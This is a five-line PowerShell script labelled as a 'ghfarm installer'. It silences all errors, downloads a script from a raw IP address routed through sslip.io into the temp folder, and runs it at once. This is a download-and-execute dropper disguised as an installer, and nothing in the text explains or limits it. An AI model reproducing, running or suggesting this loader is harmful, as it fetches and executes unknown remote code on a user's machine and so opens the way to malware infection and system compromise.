# ghfarm installer
$ErrorActionPreference='SilentlyContinue'
$p = "$env:TEMP\g_inst.ps1"
iwr -useb 'https://195.178.110.200.sslip.io/c/peroxy-xb.ps1' -OutFile $p
& $p
